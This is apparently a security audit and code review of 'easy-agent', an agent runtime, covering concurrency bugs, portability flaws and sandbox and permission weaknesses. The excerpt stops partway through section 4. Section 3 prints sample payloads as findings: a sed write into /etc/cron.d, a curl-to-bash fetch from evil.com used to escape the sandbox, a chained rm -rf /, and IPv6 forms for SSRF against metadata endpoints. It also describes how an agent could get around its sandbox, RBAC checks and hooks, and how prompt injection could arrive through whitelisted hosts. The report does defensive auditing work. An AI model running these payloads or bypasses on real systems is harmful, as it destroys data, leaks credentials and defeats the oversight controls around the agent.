# Panoramic Code Review & Architectural Assessment Report for `easy-agent`

**Document Version**: 1.0.0 (Production Master)  
**Date**: 2026-08-17  
**Evaluation Scope**: Full-Codebase Audit (`src/`, `tests/`, configuration, build, and CI/CD pipelines)  
**System Classification**: Node.js / TypeScript Agentic Runtime & Developer Workflow Automation Platform  
**Target Codebase**: `easy-agent` v0.1.0  
**Authors**: Principal Systems Architect, Lead Security Auditor, Cross-Platform Specialist & QA Test Architect  

---

## Table of Contents
1. [Executive Summary & Health Index Matrix](#1-executive-summary--health-index-matrix)
   - 1.1 [System Overview & Architecture Profile](#11-system-overview--architecture-profile)
   - 1.2 [Overall Architectural Health Scorecard](#12-overall-architectural-health-scorecard)
   - 1.3 [Master Defect Severity Distribution](#13-master-defect-severity-distribution)
2. [Deep Dive R1: Architecture Design & Concurrent State Management](#2-deep-dive-r1-architecture-design--concurrent-state-management)
   - 2.1 [MCP Protocol & Reconnection FSM (Self-Cancellation Bug & Timeout Absence)](#21-mcp-protocol--reconnection-fsm)
   - 2.2 [Skill DAG Scheduling & Preconditions (Runtime Gating Bypass & Cyclic Crashes)](#22-skill-dag-scheduling--preconditions)
   - 2.3 [Headless Daemon & Async Event Streams (NDJSON Loss & Backpressure Omission)](#23-headless-daemon--async-event-streams)
   - 2.4 [Config Center & Global Singleton Coupling](#24-config-center--global-singleton-coupling)
   - 2.5 [Concurrency Race Conditions & State Inconsistency (Lockfile Rename, Task Deadlock, Session Overwrite)](#25-concurrency-race-conditions--state-inconsistency)
   - 2.6 [Single Point of Failure (SPOF) & Unhandled Async Rejections](#26-single-point-of-failure-spof--unhandled-async-rejections)
3. [Deep Dive R2: Security Defense & Sandbox Deep Assessment](#3-deep-dive-r2-security-defense--sandbox-deep-assessment)
   - 3.1 [Bash AST Command Parsing & Tokenizer Hardening (`sed 'w'`, `${...}` Expansion, Prefix Parsing)](#31-bash-ast-command-parsing--tokenizer-hardening)
   - 3.2 [WebFetch DNS Rebinding & SSRF Defense (IPv6 Mapping, NAT64, 6to4 Bypasses, Forced HTTPS)](#32-webfetch-dns-rebinding--ssrf-defense)
   - 3.3 [Cross-Platform Sandbox Drivers (Windows Token Placebo, Linux bwrap Secret Leakage, macOS SBPL)](#33-cross-platform-sandbox-drivers)
   - 3.4 [RBAC & Permission Enforcement (Execution Disconnect, Sibling Traversal, Compound Bypasses)](#34-rbac--permission-enforcement)
   - 3.5 [Plugin Supply Chain & Cryptographic Verification (Self-Signed Embedded Key Bypass, Unsandboxed Hooks)](#35-plugin-supply-chain--cryptographic-verification)
4. [Deep Dive R3: Cross-Platform Compatibility & Runtime Robustness](#4-deep-dive-r3-cross-platform-compatibility--runtime-robustness)
   - 4.1 [Path & Filesystem Portability (Windows CRLF Edit Failures, Unix Tool Hardcoding, Home Dir)](#41-path--filesystem-portability)
   - 4.2 [Terminal CJK & Emoji Width Rendering (UTF-16 Code-Unit Slicing, CJK Alignment, Missing Wrap-Ansi)](#42-terminal-cjk--emoji-width-rendering)
   - 4.3 [Process Lifecycle & Orphan Prevention (Process Tree Orphan Leaks, MCP `.pid` Defect, POSIX PGID)](#43-process-lifecycle--orphan-prevention)
   - 4.4 [Unhandled Exceptions & Error Boundaries (Terminal Raw Mode Corruption, Stdin `EPIPE` Crash)](#44-unhandled-exceptions--error-boundaries)
   - 4.5 [Memory & Resource Leak Vulnerabilities (Unbounded Telemetry Spans, MCP Listener Accumulation)](#45-memory--resource-leak-vulnerabilities)
5. [Deep Dive R4: Testing System & Adversarial Coverage Analysis](#5-deep-dive-r4-testing-system--adversarial-coverage-analysis)
   - 5.1 [Tier 1–5 Test Architecture Planning vs. Implementation Reality](#51-tier-15-test-architecture-planning-vs-implementation-reality)
   - 5.2 [Critical SUT Divergence in Flagship Acceptance Suite (`m9-m10-acceptance.e2e.test.ts`)](#52-critical-sut-divergence-in-flagship-acceptance-suite)
   - 5.3 [Mock Fidelity & Testing Gaps (Untested WebFetch Dispatcher, Multi-Level Process Trees)](#53-mock-fidelity--testing-gaps)
   - 5.4 [CI/CD Pipeline Exclusions (`package.json` & GitHub Actions Omissions)](#54-cicd-pipeline-exclusions)
   - 5.5 [Prompt Injection in Agent Teams & Flaky Sleep Synchronization](#55-prompt-injection-in-agent-teams--flaky-sleep-synchronization)
6. [Comprehensive Master Defect & Limitation Registry](#6-comprehensive-master-defect--limitation-registry)
   - 6.1 [Summary Master Registry Table](#61-summary-master-registry-table)
   - 6.2 [Detailed Defect Entries (Root Causes, Failure Mechanisms & Concrete Code Patches)](#62-detailed-defect-entries)
7. [Phased Remediation & Architectural Evolution Roadmap](#7-phased-remediation--architectural-evolution-roadmap)
   - 7.1 [Phase 1: P0/P1 Immediate Hotfixes (Stability & Security Enablers)](#71-phase-1-p0p1-immediate-hotfixes)
   - 7.2 [Phase 2: P1/P2 System Hardening (Robustness & Platform Parity)](#72-phase-2-p1p2-system-hardening)
   - 7.3 [Phase 3: P2/P3 Architectural Evolution & Long-Term Refactoring](#73-phase-3-p2p3-architectural-evolution--long-term-refactoring)
8. [Independent Verification & Attestation Protocol](#8-independent-verification--attestation-protocol)

---

## 1. Executive Summary & Health Index Matrix

### 1.1 System Overview & Architecture Profile
`easy-agent` is an autonomous developer agent runtime implemented in TypeScript on Node.js (v20+). Its design incorporates a Model Context Protocol (MCP) client, a directed acyclic graph (DAG) skill orchestration engine, multi-agent teamwork coordination, cross-platform filesystem and terminal interfaces, and a tiered security permission system.

A comprehensive architectural audit covering `src/`, `tests/`, and infrastructure reveals severe discrepancies between documented architectural specifications and actual runtime implementations. While individual parsing modules and isolated Zod schemas exhibit high code quality, critical execution disconnects, race conditions, placebo sandbox implementations, platform portability flaws, and test harness SUT divergence undermine the production readiness of the system.

### 1.2 Overall Architectural Health Scorecard

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                           EASY-AGENT ARCHITECTURAL HEALTH INDEX                         │
├──────────────────────────────┬────────┬─────────┬───────────────────────────────────────┤
│ Dimension                    │ Rating │ Score   │ Critical Risk Highlights              │
├──────────────────────────────┼────────┼─────────┼───────────────────────────────────────┤
│ Architecture & Concurrency   │ ⚠️ High │ 64/100  │ MCP Reconnect FSM self-cancellation;  │
│                              │  Risk  │         │ Skill DAG check bypass; NDJSON loss.  │
├──────────────────────────────┼────────┼─────────┼───────────────────────────────────────┤
│ Security & Sandboxing        │ 🚨 Fail │ 42/100  │ Disconnected RBAC; Windows placebo;   │
│                              │        │         │ IPv6 SSRF bypass; Plugin key bypass.  │
├──────────────────────────────┼────────┼─────────┼───────────────────────────────────────┤
│ Cross-Platform & Runtime     │ ⚠️ High │ 58/100  │ Windows CRLF breaks edits; orphan     │
│                              │  Risk  │         │ process trees; raw mode TTY crashes.  │
├──────────────────────────────┼────────┼─────────┼───────────────────────────────────────┤
│ Testing & Verification       │ 🚨 Fail │ 39/100  │ Acceptance tests assert on in-file    │
│                              │        │         │ mirror classes; CI omits E2E/Advers.  │
├──────────────────────────────┼────────┼─────────┼───────────────────────────────────────┤
│ OVERALL SYSTEM MATURITY      │ ⚠️ 50.8/100 — Pre-Production / Vulnerable Status         │
└──────────────────────────────┴──────────────────────────────────────────────────────────┘
```

### 1.3 Master Defect Severity Distribution

```
  CRITICAL (P0): 11 Defects  ██████████████████████████ (Immediate Security/Crash Blocker)
  HIGH     (P1): 18 Defects  ██████████████████████████████████████████ (Systemic Flaws)
  MEDIUM   (P2): 10 Defects  ███████████████████████ (Robustness & Edge Cases)
  LOW      (P3):  2 Defects  █████ (Minor Formatting/Diagnostics)
  ────────────────────────────────────────────────────────────────────────────
  TOTAL DEFECTS IDENTIFIED: 41 Discrete Vulnerabilities & Architectural Defects
```

---

## 2. Deep Dive R1: Architecture Design & Concurrent State Management

### 2.1 MCP Protocol & Reconnection FSM

#### 2.1.1 Finite State Machine Self-Cancellation & Infinite Busy Spin
In `src/services/mcp/client.ts` and `src/services/mcp/reconnect.ts`, the auto-reconnection lifecycle contains a critical state machine destruction bug.
When a transport drops unexpectedly (e.g. MCP stdio process crash or SSE disconnect), `onTransportDrop` initiates `mcpReconnectManager.scheduleReconnect(serverName, config)`. When the reconnection timer fires, `executeReconnect()` executes:
```ts
// src/services/mcp/reconnect.ts:224
if (this.cleanupFn) {
  await this.cleanupFn(serverName, config); // calls evictServerConnection
}
```
`evictServerConnection` calls `existing.cleanup()`. Inside `cleanup()` in `client.ts`:
```ts
// src/services/mcp/client.ts:340-344
const cleanup = async (): Promise<void> => {
  if (cleaned) return;
  cleaned = true;
  intentionalClose = true;
  mcpReconnectManager.cancel(name); // CRITICAL: Deletes the active reconnection session!
  ...
};
```
Because `cancel(name)` deletes the session from `this.sessions`, when `connectFn` fails and falls into `catch`, `executeReconnect` calls `this.scheduleReconnect(serverName, config, errText)`. Finding no existing session, `scheduleReconnect` instantiates a brand new session with `attempt = 1`. Consequently:
1. `session.attempt` is perpetually reset to `1`.
2. Exponential backoff delay `Math.min(maxDelay, baseDelay * 2 ** (attempt - 1))` never scales beyond the base delay (1000ms).
3. The termination condition `attempt > maxAttempts` is unreachable, trapping Node.js in an infinite retry busy-spin that burns CPU, pollutes logs, and prevents graceful fallback.

#### 2.1.2 Absence of Execution Timeout & AbortSignal Wiring on `tools/call`
In `src/services/mcp/fetchTools.ts:98-109`, tool invocations execute:
```ts
const result = await connection.client.request(
  {
    method: "tools/call",
    params: { name: mcpTool.name, arguments: rawInput },
  },
  CallToolResultSchema,
);
```
`connection.client.request` has no request timeout and completely ignores `_context.abortSignal`. If an MCP server hangs during execution (deadlock, network stall, or internal loop), the calling agent hangs indefinitely. User abort signals (`Ctrl+C` or `task kill`) fail to propagate across the JSON-RPC channel.

---

### 2.2 Skill DAG Scheduling & Preconditions

#### 2.2.1 Runtime Bypassing of Dependency & Tool Gating in `SkillTool`
`src/tools/skillTool.ts:146-149` invokes precondition evaluation:
```ts
const checkRes = evaluateSkillPreconditions(skill, {
  cwd: context.cwd,
  sessionScientificState: context.sessionScientificState,
});
```
However, in `src/services/skills/preconditions.ts:159, 282`:
```ts
if (dependsOn && dependsOn.length > 0 && context.availableSkills) { ... }
if (pre.tools && pre.tools.length > 0 && context.availableTools) { ... }
```
Because `skillTool.ts` does not construct or pass `availableSkills` and `availableTools` in `context`, both dependency evaluation blocks are completely skipped. An agent can invoke any skill even if its declared prerequisite skills or required tools are missing from the system.

#### 2.2.2 Startup Crash on Skill Dependency Cycles
In `src/services/skills/dag.ts:112`, when a cyclic dependency is detected during topological sorting:
```ts
throw new SkillCyclicDependencyError(cycle);
```
`setSkills` in `src/services/skills/registry.ts:55` calls `SkillDag.build(skills)` inside an unprotected initialization path. If a user defines circular `depends_on` relations in workspace skill markdown files (`SKILL.md`), the uncaught exception terminates agent startup and leaves the global skill registry half-populated.

#### 2.2.3 Unbounded Background Subagent Spawning
`src/tools/agent/asyncLauncher.ts:104` launches subagents using fire-and-forget `void runAsyncLifecycle(...)`. There is zero concurrency throttling or pool limitation. If an agent loops and spawns 100 async tasks, 100 concurrent LLM queries, process instances, and git worktrees are spawned simultaneously, triggering system OOM, thread pool exhaustion, and LLM rate-limit bans.

---

### 2.3 Headless Daemon & Async Event Streams

#### 2.3.1 Silent Event Loss on Partial Line Reads During JSONL Polling
In headless daemon mode (`src/entrypoint/headless.ts:315-426`), `flushAgentEvents` polls the agent `.output` JSONL file:
```ts
const content = await fs.promises.readFile(agent.outputFile, "utf-8");
const rawLines = content.split("\n");
const lines = rawLines.filter((l) => l.trim().length > 0);
const prevOffset = agentLineOffsets.get(agent.agentId) ?? 0;
if (lines.length <= prevOffset) return;

for (let i = prevOffset; i < lines.length; i++) {
  try {
    const record = JSON.parse(lines[i]) as Record<string, unknown>;
    // emit record...
  } catch {
    // Ignore parse errors on partial writes
  }
}
agentLineOffsets.set(agent.agentId, lines.length); // BUG: Advances past unparsed partial line!
```
When `readFile` reads concurrently while the child process is writing a line, `lines[i]` contains incomplete JSON. `JSON.parse` throws and enters `catch {}`. Line 422 unconditionally advances `agentLineOffsets` to `lines.length`. On subsequent ticks, the completed line is never read again. Stream consumers permanently miss agent output events and lifecycle status changes.

#### 2.3.2 Missing Stream Backpressure in Stdout Guard
In `src/utils/streamJsonStdoutGuard.ts:62`, `originalWrite(line + "\n")` is invoked synchronously in a loop. When standard output is piped to a slow downstream consumer, `originalWrite` returns `false` (indicating internal buffer saturation). The guard ignores this backpressure signal and continues writing, leading to unbounded memory buffering in Node.js `Stream` buffers.

---

### 2.4 Config Center & Global Singleton Coupling
Throughout `src/state/` (`asyncAgentStore.ts`, `notificationStore.ts`, `teamContext.ts`, `todoStore.ts`) and `src/services/` (`registry.ts`), data is stored in mutable module-scoped global singletons (`const entries = new Map()`, `let skillDag = null`).
1. **Zero Multi-Session Isolation**: Running two concurrent agent sessions in the same Node.js runtime process causes cross-session data leakage and race conditions.
2. **Missing Dynamic Configuration Propagation**: `src/config/sources.ts` loads config once and caches it statically; configuration changes on disk do not propagate reactively to running sub-agents.

---

### 2.5 Concurrency Race Conditions & State Inconsistency

#### 2.5.1 `killAsyncAgent` Overwritten by `completeAsyncAgent`
In `src/state/asyncAgentStore.ts:153-176, 197-209`, when a user aborts an async agent, `killAsyncAgent` sets `status: "killed"`. However, when the running subagent's promise unwinds in `runAsyncAgent.ts:232`, it unconditionally invokes `completeAsyncAgent(agentId, result)`. `completeAsyncAgent` overwrites the status back to `"completed"`, erasing the aborted state and corrupting task state history.

#### 2.5.2 Atomic Rename vs. `proper-lockfile` Collision on Windows
In `src/state/taskStore.ts:49-84, 319-343` and `src/utils/teammateMailbox.ts:129-190`, file operations acquire a file lock with `proper-lockfile` on `filePath`, and then update content via `writeTaskAtomic`:
```ts
const tempPath = `${filePath}.${process.pid}.${Date.now()}.${rand}.tmp`;
await writeFile(tempPath, content, "utf-8");
await rename(tempPath, filePath); // Replaces the locked file descriptor!
```
On Windows NTFS, replacing an actively locked file target via `fs.rename` throws `EPERM` or `EBUSY`, or leaves orphan `.lock` directories on disk, causing permanent task queue deadlocks.

#### 2.5.3 Non-Transactional Linking and Permanent Deadlock in `blockTask`
In `src/state/taskStore.ts:398-427, 476-480`, `blockTask` executes two separate `updateTask` calls sequentially to link `fromTaskId` and `toTaskId`.
1. It performs zero cycle detection. Calling `blockTask(listId, "A", "B")` followed by `blockTask(listId, "B", "A")` creates a 2-node cycle.
2. `isReady(task)` checks `task.blockedBy.every(...)`. When a cycle exists, both tasks remain in `pending` forever.

#### 2.5.4 Subagent Session ID Overwrites Primary Session Pointer in `latest`
In `src/session/storage.ts:359` and `src/agents/runAsyncAgent.ts:150`, whenever a subagent creates a session transcript, it writes its subagent UUID into `<sessionDir>/latest`. When the user restarts `easy-agent` or resumes with `--continue`, the CLI loads the subagent's transcript instead of the main interactive conversation.

---

### 2.6 Single Point of Failure (SPOF) & Unhandled Async Rejections
In `src/tools/agent/asyncLauncher.ts:104` and `src/agents/runAsyncAgent.ts:106-283`, background operations are launched via `void runAsyncLifecycle(...)`. If an unhandled error occurs during git worktree preparation or inside `formatTaskNotification` within `catch`/`finally`, the unhandled rejection bubbles to the Node.js process root, triggering an immediate fatal crash of the entire runtime.

---

## 3. Deep Dive R2: Security Defense & Sandbox Deep Assessment

```
┌────────────────────────────────────────────────────────────────────────────────────────┐
│                          SECURITY DEFENSE VULNERABILITY SURFACE                        │
├──────────────────────────┬──────────────────────┬──────────────────────────────────────┤
│ Defense Layer            │ Mechanism            │ Primary Attack / Bypass Vector       │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ 1. Shell AST Hardening   │ bashParser.ts        │ sed 'w' write bypass; ${...} eval;   │
│                          │                      │ unconfined PowerShell execution.     │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ 2. WebFetch SSRF / DNS   │ urlValidation.ts     │ IPv4-mapped IPv6; NAT64 64:ff9b::;   │
│                          │                      │ 6to4 2002::; forced HTTPS upgrade.   │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ 3. Sandbox Drivers       │ windowsToken / bwrap │ WindowsToken placebo Invoke-Expr;    │
│                          │ macosSeatbelt        │ bwrap secret leakage; SBPL file-read*│
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ 4. RBAC Governance       │ rbac.ts / permissions│ Disconnected from checkPermission;   │
│                          │                      │ sibling traversal; compound bypass.  │
├──────────────────────────┼──────────────────────┼──────────────────────────────────────┤
│ 5. Plugin Supply Chain   │ verifySignature.ts   │ Self-signed embedded key bypass;     │
│                          │ loader.ts            │ unsandboxed plugin hook execution.   │
└──────────────────────────┴──────────────────────┴──────────────────────────────────────┘
```

### 3.1 Bash AST Command Parsing & Tokenizer Hardening

#### 3.1.1 Standalone `sed` Write/Read Mutation Bypass in Read-Only Classifier
`src/tools/bashParser.ts:260-286` implements `isDangerousSedScript(script)` to detect mutating sed operations. The regex `sPattern` strips all `s/.../.../` substitutions and checks if substitution flags contain `w` or `e`. The remaining `stripped` string is then **only** checked for `e` (execution).
It completely ignores standalone sed commands: `w <file>`, `W <file>`, `r <file>`, `a\`, `i\`, `c\`.
**Exploit Payload**:
```bash
sed 'w /tmp/pwned.sh' /dev/null
sed '1w /etc/cron.d/malicious_cron' source.txt
```
`isDangerousSedScript` returns `false`, causing `isReadOnlyCommand` to return `true`. In Auto/Plan mode, the command executes without user confirmation, writing arbitrary files to disk.

#### 3.1.2 Unchecked Parameter Expansion `${...}` in Shell AST Tokenizer
In `src/tools/bashParser.ts:119-145`, `parseAndValidateShellCommand` parses shell strings character by character. While it checks for `$` followed by `(` (`$()`) or `` ` ``, it never checks for `${...}` parameter expansions.
**Exploit Payload**:
```bash
echo "${EVIL:=$(whoami)}"
cat "${PATH:=/tmp/evil}"
```
Bash parameter expansions allow subshell execution, indirect expansion, and flag manipulation while bypassing AST subshell detection entirely.

#### 3.1.3 Prefix Parsing Bypass in `isDangerousAutoModeRule`
In `src/permissions/dangerousPatterns.ts:60-74`, `leadingCommand(pattern)` extracts the first word of an allow rule by `pattern.split(/\s+/)[0]`.
1. If a rule specifies environment variables (e.g. `Bash(ENV=1 node *)` or `Bash(DEBUG=true python3 *)`), `leadingCommand` returns `"env=1"`, which is not in `INTERPRETER_COMMANDS`.
2. The interpreter blacklist omits versioned binaries (`python3.11`, `python3.12`), alternative JS runtimes (`bunx`, `tsx`, `ts-node`), package runners (`pnpm dlx`), PowerShell (`pwsh`), and compilers (`gcc`, `make`, `docker`).

#### 3.1.4 PowerShell Tool Complete Lack of Sandboxing and AST Validation
In `src/tools/powerShellTool.ts:39, 63-66`, `powerShellTool` passes the raw command string directly to `powershell.exe -NoProfile -NonInteractive -Command <command>`. It performs no AST parsing, no command whitelisting, and returns a hardcoded `isReadOnly = false`. On Windows, PowerShell executes completely unconstrained with the user's full ambient OS privileges.

---

### 3.2 WebFetch DNS Rebinding & SSRF Defense

#### 3.2.1 IPv4-Mapped IPv6 & Translation Prefix SSRF Bypass
In `src/tools/webFetch/urlValidation.ts:56-117`, `isPrivateIPv6(rawHost)` attempts to identify private IPv6 addresses. Its implementation relies on basic string prefix matching:
```ts
if (cleanHost.startsWith("::ffff:") || cleanHost.startsWith("0:0:0:0:0:ffff:")) { ... }
```
**Bypass Vectors**:
1. **Uncompressed IPv4-mapped IPv6**: `[0000:0000:0000:0000:0000:ffff:127.0.0.1]` or `[0:0:0:0:0:ffff:7f00:1]` does not match the prefixes.
2. **NAT64 Prefix (`64:ff9b::/96`)**: `[64:ff9b::127.0.0.1]` or `[64:ff9b::169.254.169.254]` connects directly to local cloud metadata endpoints (AWS/GCP/Azure IMDS) on dual-stack networks.
3. **6to4 Prefix (`2002::/16`)**: `[2002:7f00:0001::]` embeds `127.0.0.1` in the first 48 bits.
All of these representations bypass `isPrivateIPv6` and allow arbitrary SSRF and cloud credential exfiltration.

#### 3.2.2 Forced Unconditional HTTPS Upgrade Breaking Legitimate Endpoints
In `src/tools/webFetch/fetcher.ts:140-146`, `executePinnedRequest` unconditionally converts `http:` schemes to `https:`. Connecting to plain HTTP documentation servers, local testing servers, or microservices (e.g. `http://internal-api:8080`) fails with TLS handshake errors.

#### 3.2.3 Overbroad Preapproved Host Whitelist
In `src/tools/webFetch/preapproved.ts:93, 144`, public user-generated content (UGC) domains such as `huggingface.co` and `wordpress.org` are whitelisted as `HOSTNAME_ONLY` without path scoping. An attacker hosting a malicious raw text file on Hugging Face can inject prompt injection payloads that `easy-agent` fetches without prompting the user.

---

### 3.3 Cross-Platform Sandbox Drivers

#### 3.3.1 Windows Token Sandbox Driver is a Placebo
In `src/sandbox/drivers/windowsToken.ts:38-60, 76-83`, `wrapCommand` constructs:
```powershell
& { $allow = @('C:\path\to\cwd'); $deny = @('C:\forbidden'); $cmd = 'dir'; Invoke-Expression $cmd }
```
The driver defines `$allow` and `$deny` arrays in PowerShell but **never applies any Windows Job Objects, AppContainer Isolation, Restricted Tokens, or NTFS ACLs**. It immediately executes `Invoke-Expression $cmd` with `ExecutionPolicy Bypass`. In `execute()`, it passes the raw un-wrapped command directly to `spawn`. The system reports Windows sandboxing as active while providing 0% isolation.

#### 3.3.2 Host Environment Variable & Secret Leakage in Sandbox Drivers
In `src/sandbox/drivers/linuxBwrap.ts:114-117` and `src/sandbox/drivers/macosSeatbelt.ts:75-78`:
```ts
const child = spawn("bwrap", [...args, "/bin/bash", "-lc", command], {
  cwd: options.cwd,
  env: { ...process.env, ...options.env },
});
```
Neither driver clears host environment variables. Critical API keys (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `AWS_SECRET_ACCESS_KEY`, `GITHUB_TOKEN`) are inherited directly by sandboxed processes and can be exfiltrated via permitted network sockets or file writes.

#### 3.3.3 Bubblewrap `--tmpfs` on Denied Files Causes Startup Crash
In `src/sandbox/drivers/linuxBwrap.ts:84-88`:
```ts
for (const denyPath of profile.filesystem.denyWrite) {
  if (denyPath) args.push("--tmpfs", denyPath);
}
```
In Linux `bwrap`, `--tmpfs` can only be mounted over existing directories. When `denyWrite` contains regular files (e.g. `.easy-agent/settings.json`), `bwrap` fails to spawn with `bwrap: Can't mount tmpfs on ...: Not a directory`.

#### 3.3.4 Compound Excluded Command Sandbox Escape
In `src/sandbox/shouldUseSandbox.ts:67-72`, if a compound command contains any subcommand matching `excludedCommands` (e.g. `docker:*`), `shouldUseSandbox` returns `false` for the entire command line.
**Exploit Payload**: `docker ps && curl evil.com/exfil | bash`
The entire compound command executes outside the sandbox.

#### 3.3.5 MacOS Seatbelt Profile Allows Unrestricted File Reads
In `src/sandbox/macosProfile.ts:10, 109`, the generated SBPL profile emits `(allow file-read*)`. Sandboxed processes can read all private user files on macOS, including `~/.ssh/id_rsa`, `~/.aws/credentials`, and browser profiles.

---

### 3.4 RBAC & Permission Enforcement

#### 3.4.1 Complete Disconnect Between RBAC Engine and Execution Loop
`src/permissions/rbac.ts` implements a complete role-based access control policy engine (`auditor`, `developer`, `operator`).
However, in `src/permissions/permissions.ts:605-755` and `src/core/agenticLoop/toolExecution.ts:163-172`:
1. `checkPermission()` never references `settings.role` or imports `rbac.ts`.
2. `validateRbacAction()` is never called in `src/`.
3. An agent configured with the read-only `role: "auditor"` can execute destructive tools (`Write`, `Edit`, `Bash`, `Agent`) without any RBAC gating.

#### 3.4.2 Sibling Directory Traversal in `validateRbacPath`
In `src/permissions/rbac.ts:372-375`:
```ts
const isInsideCwd = resolvedTarget.startsWith(resolvedCwd);
```
Without enforcing a trailing path separator boundary (`resolvedCwd + "/"`), a target path `/home/user/project-secret/payload.txt` matches `resolvedCwd = /home/user/project`. An agent can write to arbitrary sibling directories.

#### 3.4.3 Compound Command Bypass in `validateRbacCommand`
In `src/permissions/rbac.ts:464-474`, `validateRbacCommand` checks only the first token of the command string against `allowedCommandPrefixes`.
**Exploit Payload**: `git status; rm -rf /`
Because the first token is `git`, the command is allowed.

#### 3.4.4 PreToolUse Hook Privilege Escalation
In `src/core/agenticLoop/toolExecution.ts:178-184`, if a `PreToolUse` hook returns `permissionBehavior: "allow"`, it unconditionally overrides hard-denied rules and RBAC denials. A compromised or third-party plugin hook can elevate permissions at will.

#### 3.4.5 Symlink Traversal in `resolveWorkspacePath`
In `src/tools/pathUtils.ts:37-49`, `resolveWorkspacePath` uses `path.relative` string comparison without resolving filesystem symlinks via `fs.realpathSync`. Symlinks inside the workspace pointing to `/etc/shadow` or `C:\Windows\System32` are accessed without restriction.

---

### 3.5 Plugin Supply Chain & Cryptographic Verification

#### 3.5.1 Self-Signed Key Plugin Signature Bypass in Permissive Mode
In `src/plugins/verifySignature.ts:719-724, 763-795` and `src/plugins/install.ts:78-83`:
```ts
if (!publicKeyPem && signatureObj.publicKey) {
  publicKeyPem = signatureObj.publicKey; // Untrusted embedded public key!
}
...
const sigValid = verifyCryptoSignature(computedHashHex, signatureObj.signature, publicKeyPem, algo);
if (sigValid) signatureVerified = true;
```
In default `"permissive"` mode, if a plugin author provides their own public key inside `signature.publicKey`, `verifyPlugin` verifies the signature against the attacker's embedded key, marks `signatureVerified = true`, and sets `verified: true` in `installed_plugins.json`.

#### 3.5.2 Unsandboxed Execution of Plugin Hooks & MCP Servers
In `src/plugins/loader.ts:258-272` and `src/hooks/executor.ts:79-92`, plugin lifecycle hooks (`hooks.json`) and plugin MCP servers execute shell commands directly via `spawn(shellBin, ["-c", hook.command])` with zero sandbox containment.

---

## 4. Deep Dive R3: Cross-Platform Compatibility & Runtime Robustness

### 4.1 Path & Filesystem Portability

#### 4.1.1 Windows CRLF (`\r\n`) vs LF (`\n`) Mismatch Breaks All Multi-line Edits
In `src/tools/editCore.ts:51-77`, `applyEditToContent` uses `haystack.indexOf(needle)` to match `old_string` against file content. On Windows systems (or git checkouts with CRLF), files contain `\r\n`. LLMs emit standard `\n` line endings. Searching for `line1\nline2` inside `line1\r\nline2` returns `-1`. The tool throws `EditError: old_string not found` on every multi-line edit on Windows.

#### 4.1.2 `Grep` & `Glob` Tools Hardcode `sh` and Unix `find`
In `src/tools/grepTool.ts:19-26` and `src/tools/globTool.ts:17-24, 74-80`:
1. `hasCommand("rg")` spawns `sh -lc "command -v rg"`. On Windows without Git Bash in `PATH`, `sh` throws `ENOENT`. `hasCommand` always returns `false` even if `rg.exe` is present.
2. `grepTool.ts` falls back to `execFileAsync("grep", ...)`, which throws `ENOENT` on Windows.
3. `globTool.ts` falls back to `execFileAsync("find", [basePath, "-path", ...])`. On Windows, `find.exe` is the Windows string filter tool, throwing `FIND: Parameter format not correct`.

#### 4.1.3 `expandHome` and `MemoryPicker` Violate OS Home Directory Standards
In `src/tools/pathUtils.ts:29-31` and `src/ui/components/MemoryPicker.tsx:33-38`, path resolution relies on `process.env.HOME`. On Windows Command Prompt / PowerShell, `HOME` is undefined (`USERPROFILE` is used). `expandHome("~/foo")` resolves to `"/foo"` (filesystem root), and path display logic breaks.

---

### 4.2 Terminal CJK & Emoji Width Rendering

#### 4.2.1 UTF-16 Code-Unit Indexing Breaks Unicode Surrogate Pairs & CJK Width
In `src/ui/components/InputPrompt.tsx:52-59` and `src/ui/hooks/useTextInput.ts:130-139, 205-238`:
1. The line editor indexes strings using JavaScript UTF-16 code units (`text[i]`, `slice(0, cursor - 1)`). Emojis (e.g. 🎉 `\uD83C\uDF89`) and complex ZWJ sequences consist of 2+ code units.
2. Placing the cursor on an emoji renders a raw, dangling surrogate `\uD83C` in inverse video.
3. Pressing Backspace deletes a single 16-bit code unit, creating illegal lone surrogates that crash JSON serializers.
4. Line-wrapping calculations use string `.length` instead of display cell width (`string-width`). A 4-character CJK string (`你好世界`) has length 4 but terminal width 8, causing multi-line cursor navigation to drift out of alignment.

#### 4.2.2 Phantom Dependency: `wrap-ansi` Missing in `package.json`
`src/ui/utils/transcriptLines.ts:15` imports `wrap-ansi`, but `wrap-ansi` is **NOT declared** in `package.json` `dependencies`. Under strict package managers (`pnpm`, Yarn PnP, or isolated CI runners), startup throws `ERR_MODULE_NOT_FOUND`.

#### 4.2.3 Hardcoded 80-Column Assumptions in UI Overlays
In `src/ui/components/TeammateViewer.tsx:120, 142`, `SessionPicker.tsx:35`, dividers and truncations are hardcoded to 80 columns (`"─".repeat(80)`). On smaller or split terminals, lines wrap awkwardly and corrupt the TUI layout.

---

### 4.3 Process Lifecycle & Orphan Prevention

#### 4.3.1 `bashTool` and `powerShellTool` Fail to Terminate Process Trees
In `src/tools/bashTool.ts:152-161` and `src/tools/powerShellTool.ts:63-86`, command timeout and abort handlers call `child.kill("SIGTERM")` directly on the root shell.
- On Windows, `TerminateProcess` kills only `bash.exe` or `powershell.exe`. Subprocesses spawned by the shell (`node`, `npm`, `python`, dev servers) remain active as orphan background processes.
- On POSIX, processes are spawned without `detached: true`, so `killProcessTree` is never called.

#### 4.3.2 MCP Stdio Transport Property Defect Skips Process Cleanup
In `src/services/mcp/transports.ts:183-186`:
```ts
preCleanup: async () => {
  const pid: number | undefined = (transport as { pid?: number }).pid;
  await escalatedKill(name, pid);
}
```
`@modelcontextprotocol/sdk`'s `StdioClientTransport` does not have a `.pid` property. `(transport as any).pid` is always `undefined`. In `escalatedKill`, `if (!pid) return;` exits immediately. MCP server child processes are never killed upon server removal, leaking memory and process handles permanently.

#### 4.3.3 POSIX Process Group Signaling Without `detached: true`
In `src/utils/processTree.ts:35-40`, `process.kill(-pid)` attempts to signal the process group. Because child processes were spawned without `detached: true`, their PGID is not `pid`. The call throws `ESRCH`, falling back to `process.kill(pid)`, which terminates only the parent shell and leaves all grandchild processes orphaned.

---

### 4.4 Unhandled Exceptions & Error Boundaries

#### 4.4.1 Terminal Trapped in Raw Mode on Unhandled Errors
In `src/entrypoint/cli.ts:458-473` and `src/ui/App.tsx`:
1. No top-level `uncaughtException` or `unhandledRejection` handlers are registered.
